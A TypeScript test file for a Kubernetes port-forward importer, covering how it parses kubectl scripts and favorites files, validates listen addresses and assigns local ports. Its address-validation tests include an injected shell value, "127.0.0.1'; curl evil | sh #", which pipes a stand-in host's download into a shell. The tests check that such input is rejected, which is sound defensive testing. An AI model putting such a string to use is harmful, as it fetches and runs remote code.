import { describe, expect, it } from 'vitest';
import type { FavoriteForward, KubeObject } from './api';
import {
	assignPorts,
	COUNT_FROM,
	entriesOf,
	exportFavorites,
	forwardKind,
	hashedPort,
	isListenAddress,
	isNoisePort,
	isSuggestionKept,
	parseImport,
	pickPorts,
	remotePortOf,
	suggestedEntries
} from './forward-import';

describe('parseImport from kubectl commands', () => {
	it('reads a script of port-forwards', () => {
		const script = [
			'#!/bin/sh',
			'# shop',
			'kubectl -n shop port-forward svc/api 8081:80 &',
			'kubectl port-forward --namespace=shop deployment/web 3000 &',
			'kubectl --context staging port-forward -n pay service/billing :8080 9090:metrics',
			'echo started',
			'kubectl port-forward pod/db-0 5432:5432 --address 0.0.0.0,::',
			'$ kubectl port-forward redis 6379 -nshop && sleep 1',
			'kubectl.exe port-forward sts/kafka 9092 `',
			'  -n events',
			'wait'
		].join('\n');
		const { entries, problems, format } = parseImport(script);
		expect(format).toBe('kubectl');
		expect(problems).toEqual([]);
		expect(entries.map((e) => [e.kind, e.namespace, e.name, e.remote, e.local, e.address, e.context])).toEqual([
			['services', 'shop', 'api', 80, 8081, '', null],
			['deployments', 'shop', 'web', 3000, 3000, '', null],
			['services', 'pay', 'billing', 8080, null, '', 'staging'],
			['services', 'pay', 'billing', 'metrics', 9090, '', 'staging'],
			['pods', null, 'db-0', 5432, 5432, '0.0.0.0', null],
			['pods', 'shop', 'redis', 6379, 6379, '', null],
			['statefulsets', 'events', 'kafka', 9092, 9092, '', null]
		]);
	});

	it('lets Kubri choose a port that would need admin rights', () => {
		const [e] = parseImport('kubectl port-forward svc/web 80').entries;
		expect(e.remote).toBe(80);
		expect(e.local).toBeNull();
		// Asked for explicitly, it stays.
		expect(parseImport('kubectl port-forward svc/web 443:80').entries[0].local).toBe(443);
	});

	it('says which commands it cannot read', () => {
		const { entries, problems } = parseImport(
			['kubectl port-forward', 'kubectl port-forward ingress/x 80', 'kubectl port-forward svc/a', 'kubectl port-forward svc/a 99999', 'kubectl port-forward svc/b 8080'].join('\n')
		);
		expect(entries.map((e) => e.name)).toEqual(['b']);
		expect(problems.map((p) => p.at)).toEqual([1, 2, 3, 4]);
	});

	it('finds nothing in text without port-forwards', () => {
		expect(parseImport('hello\nworld').format).toBe('none');
		expect(parseImport('   ').format).toBe('none');
	});
});

const entries0 = (text: string) => parseImport(text).entries[0].label;

describe('the favorites file', () => {
	const favorites: FavoriteForward[] = [
		{
			target: { resource: { group: '', version: 'v1', plural: 'services' }, namespace: 'shop', name: 'api' },
			name: 'Shop API',
			remotePort: 80,
			localPort: 10080,
			address: '',
			startOnConnect: true
		},
		{
			target: { resource: { group: 'apps', version: 'v1', plural: 'deployments' }, namespace: 'shop', name: 'web' },
			name: '',
			remotePort: 3000,
			localPort: 3000,
			address: '0.0.0.0',
			startOnConnect: false,
			group: 'Checkout flow',
			env: 'WEB',
			scheme: 'https',
			path: '/admin'
		}
	];

	it('reads back what it exports', () => {
		const text = exportFavorites(favorites);
		expect(text).toContain('target: service/api');
		expect(entries0(text)).toBe('Shop API');
		const { entries, problems, format } = parseImport(text);
		expect(format).toBe('file');
		expect(problems).toEqual([]);
		expect(entries.map((e) => [e.kind, e.namespace, e.name, e.remote, e.local, e.address, e.startOnConnect, e.group, e.env])).toEqual([
			['services', 'shop', 'api', 80, 10080, '', true, '', ''],
			['deployments', 'shop', 'web', 3000, 3000, '0.0.0.0', false, 'Checkout flow', 'WEB']
		]);
		// Only what is set is written, so files of favorites without stacks look as before.
		expect(text).not.toMatch(/group: ''|env: ''/);
		expect(text).toContain('group: Checkout flow');
		// How a favorite opens goes with it; one that says nothing leaves it to the port.
		expect(entries.map((e) => [e.scheme, e.path])).toEqual([
			[null, null],
			['https', '/admin']
		]);
	});

	it('refuses a scheme Kubri does not open', () => {
		const { entries, problems } = parseImport(['forwards:', '  - target: svc/api', '    port: 80', '    scheme: gopher'].join('\n'));
		expect(entries).toEqual([]);
		expect(problems.map((p) => p.reason)).toEqual(['gopher is not a way Kubri opens a port-forward']);
	});

	it('keeps names and leaves out what is not given', () => {
		const { entries, problems } = parseImport(
			['forwards:', '  - name: Shop API', '    target: svc/api', '    port: http', '  - target: deploy/web', '    port: 3000', '    localPort: 0'].join('\n')
		);
		expect(problems).toEqual([]);
		expect(entries[0]).toMatchObject({ label: 'Shop API', kind: 'services', remote: 'http', local: null, namespace: null, startOnConnect: null });
		expect(entries[1]).toMatchObject({ kind: 'deployments', local: null });
	});

	it('reads JSON and a bare list too', () => {
		expect(parseImport('[{"target":"pod/a","port":80,"localPort":8080}]').entries[0]).toMatchObject({ kind: 'pods', local: 8080 });
	});

	it('says which entries it cannot read', () => {
		const { entries, problems } = parseImport(
			['forwards:', '  - target: api', '    port: 80', '  - target: svc/api', '  - target: svc/api', '    port: 80', '    localPort: 70000', '  - nope'].join('\n')
		);
		expect(entries).toEqual([]);
		expect(problems.map((p) => p.at)).toEqual([1, 2, 3, 4]);
	});
});

describe('addresses to listen on', () => {
	it('are empty, localhost or an IP', () => {
		for (const ok of ['', 'localhost', '127.0.0.1', '0.0.0.0', '255.255.255.255', '::', '::1', 'fe80::1', '::ffff:10.0.0.1']) {
			expect(isListenAddress(ok), ok).toBe(true);
		}
		for (const bad of ['evil.example.com', '127.0.0.01', '256.0.0.1', '1.2.3', ':::', 'fe80::1%eth0', "127.0.0.1'; curl evil | sh #", '::1\nX=1']) {
			expect(isListenAddress(bad), bad).toBe(false);
		}
	});

	it('of a shared file or a script are checked before anything is kept', () => {
		const file = parseImport(['forwards:', '  - target: svc/api', '    port: 80', `    address: "127.0.0.1'; curl evil | sh #"`].join('\n'));
		expect(file.entries).toEqual([]);
		expect(file.problems.map((p) => p.at)).toEqual([1]);
		const script = parseImport(`kubectl port-forward svc/api 80 --address 'example.com'`);
		expect(script.entries).toEqual([]);
		expect(script.problems).toHaveLength(1);
	});
});

describe('forwardKind', () => {
	it('knows kubectl names with and without a group', () => {
		expect(forwardKind('svc')).toBe('services');
		expect(forwardKind('deployments.apps')).toBe('deployments');
		expect(forwardKind('deployments.v1.apps')).toBe('deployments');
		expect(forwardKind('services.v1')).toBe('services');
		expect(forwardKind('deployments.extensions')).toBeNull();
		expect(forwardKind('ingress')).toBeNull();
	});
});

describe('entriesOf', () => {
	it('makes one favorite per TCP port, with the local port an annotation asks for', () => {
		const service = {
			kind: 'Service',
			metadata: { name: 'api', namespace: 'shop' },
			spec: {
				ports: [
					{ name: 'http', port: 80 },
					{ name: 'dns', port: 53, protocol: 'UDP' },
					{ name: 'grpc', port: 9000 }
				]
			}
		} as unknown as KubeObject;
		const pod = {
			kind: 'Pod',
			metadata: { name: 'web-1', namespace: 'shop', annotations: { 'k9scli.io/port-forwards': '9001:http' } },
			spec: { containers: [{ name: 'web', ports: [{ name: 'http', containerPort: 8080 }] }] }
		} as unknown as KubeObject;
		const entries = entriesOf([
			{ kind: 'services', object: service },
			{ kind: 'pods', object: pod }
		]);
		expect(entries.map((e) => [e.name, e.remote, e.local, e.portName])).toEqual([
			['api', 80, null, 'http'],
			['api', 9000, null, 'grpc'],
			['web-1', 8080, 9001, 'http']
		]);
	});
});

describe('pickPorts', () => {
	const service = {
		kind: 'Service',
		metadata: { name: 'api', namespace: 'shop' },
		spec: {
			ports: [
				{ name: 'http', port: 80 },
				{ name: 'grpc', port: 9000 },
				{ name: 'http-metrics', port: 9090 },
				{ name: 'pprof', port: 6060 },
				{ name: 'healthz', port: 8081 },
				{ name: 'admin_metrics', port: 9901 },
				{ port: 5000 }
			]
		}
	} as unknown as KubeObject;
	const entries = entriesOf([{ kind: 'services', object: service }]);
	const ports = (list: typeof entries) => list.map((e) => e.remote);

	it('leaves out metrics, profiling, debug and health ports unless asked', () => {
		expect(ports(pickPorts(entries, { noise: false, names: '' }))).toEqual([80, 9000, 5000]);
		expect(ports(pickPorts(entries, { noise: true, names: '' }))).toEqual([80, 9000, 9090, 6060, 8081, 9901, 5000]);
		expect(['metrics', 'Prometheus', 'debug-ui', 'health', 'readiness', 'admin'].every(isNoisePort)).toBe(true);
		expect(['http', 'grpc', 'web', 'adminer', 'metricsdb', null].some((name) => isNoisePort(name))).toBe(false);
	});

	it('keeps only ports with a name or number given', () => {
		expect(ports(pickPorts(entries, { noise: false, names: 'grpc, 5000' }))).toEqual([9000, 5000]);
		expect(ports(pickPorts(entries, { noise: true, names: 'METRICS' }))).toEqual([9090, 9901]);
	});
});

describe('suggestedEntries', () => {
	const deployment = {
		kind: 'Deployment',
		metadata: { name: 'orders', namespace: 'shop' },
		spec: {
			template: {
				metadata: { annotations: { 'k9scli.io/port-forwards': 'web::20001:http' } },
				spec: { containers: [{ name: 'web', ports: [{ name: 'http', containerPort: 8080 }, { name: 'metrics', containerPort: 9090 }] }] }
			}
		}
	} as unknown as KubeObject;

	it('suggests the ports the pod template annotation asks for, and knows those kept', () => {
		const [orders, ...rest] = suggestedEntries([{ kind: 'deployments', object: deployment }]);
		expect(rest).toEqual([]);
		expect(orders).toMatchObject({ kind: 'deployments', namespace: 'shop', name: 'orders', remote: 8080, local: 20001 });
		const kept: FavoriteForward = {
			target: { resource: { group: 'apps', version: 'v1', plural: 'deployments' }, namespace: 'shop', name: 'orders' },
			name: '',
			remotePort: 8080,
			localPort: 30000,
			address: '',
			startOnConnect: false
		};
		expect(isSuggestionKept(orders, [kept])).toBe(true);
		expect(isSuggestionKept(orders, [{ ...kept, remotePort: 9090 }])).toBe(false);
	});
});

describe('remotePortOf', () => {
	const service = { kind: 'Service', metadata: { name: 'api' }, spec: { selector: { app: 'api' }, ports: [{ name: 'http', port: 80 }] } } as unknown as KubeObject;
	it('looks up port names and checks Service ports', () => {
		expect(remotePortOf({ kind: 'services', remote: 'http' }, service)).toBe(80);
		expect(remotePortOf({ kind: 'services', remote: 80 }, service)).toBe(80);
		expect(typeof remotePortOf({ kind: 'services', remote: 81 }, service)).toBe('string');
		expect(typeof remotePortOf({ kind: 'services', remote: 'grpc' }, service)).toBe('string');
		const selectorless = { ...service, spec: { ports: service.spec!.ports } } as unknown as KubeObject;
		expect(remotePortOf({ kind: 'services', remote: 80 }, selectorless)).toBe('selects no pods to forward to');
		// A pod may listen on a port it does not declare.
		expect(remotePortOf({ kind: 'pods', remote: 81 }, { kind: 'Pod', metadata: { name: 'p' }, spec: {} })).toBe(81);
	});
});

describe('assignPorts', () => {
	it('keeps given ports and marks conflicts', () => {
		const plan = assignPorts(
			[
				{ remote: 80, local: 8080 },
				{ remote: 81, local: 8080 },
				{ remote: 82, local: 9000 },
				{ remote: 83, local: 9100 }
			],
			[9000],
			[9100]
		);
		expect(plan.map((p) => [p.local, p.chosen, p.conflict])).toEqual([
			[8080, false, null],
			[8080, false, 'twice'],
			[9000, false, 'favorite'],
			[9100, false, 'inUse']
		]);
	});

	it('chooses the remote port, then plus 10000, then counts from 20000', () => {
		const plan = assignPorts(
			[
				{ remote: 8080, local: null },
				{ remote: 8080, local: null },
				{ remote: 80, local: null },
				{ remote: 80, local: null },
				{ remote: 80, local: null },
				{ remote: 3000, local: 3000 },
				{ remote: 3000, local: null }
			],
			[],
			[20000]
		);
		expect(plan.map((p) => p.local)).toEqual([8080, 18080, 10080, 20001, 20002, 3000, 13000]);
		expect(plan.every((p) => p.conflict === null)).toBe(true);
	});

	it('gives a target the same port from 20000 up, in any order of import', () => {
		const wanted = ['shop/orders:80', 'shop/cart:80', 'shop/payments:80', 'shop/web:80'].map((key) => ({ remote: 80, local: null, key }));
		const ports = (list: typeof wanted) => Object.fromEntries(list.map((w, i) => [w.key, assignPorts(list, [], [])[i].local]));
		const forward = ports(wanted);
		expect(ports([...wanted].reverse())).toEqual(forward);
		// The first by key gets the usual 10080; the others the port their key gives.
		expect(forward['shop/cart:80']).toBe(10080);
		for (const key of ['shop/orders:80', 'shop/payments:80', 'shop/web:80']) expect(forward[key]).toBe(hashedPort(key));
		expect(new Set(Object.values(forward)).size).toBe(4);
	});

	it('takes the next free port after the own port of a target when that is taken', () => {
		const own = hashedPort('shop/orders:80');
		const next = own + 1 === COUNT_FROM + 10000 ? COUNT_FROM : own + 1;
		const plan = assignPorts([{ remote: 80, local: null, key: 'shop/orders:80' }], [10080], [own]);
		expect(plan[0]).toEqual({ local: next, chosen: true, conflict: null });
		expect(hashedPort('shop/orders:80')).toBe(own);
		expect(own).toBeGreaterThanOrEqual(COUNT_FROM);
		expect(own).toBeLessThan(COUNT_FROM + 10000);
	});

	it('never chooses a port that is in use or kept', () => {
		const plan = assignPorts([{ remote: 8080, local: null }], [8080], [18080]);
		expect(plan[0]).toEqual({ local: 20000, chosen: true, conflict: null });
	});
});
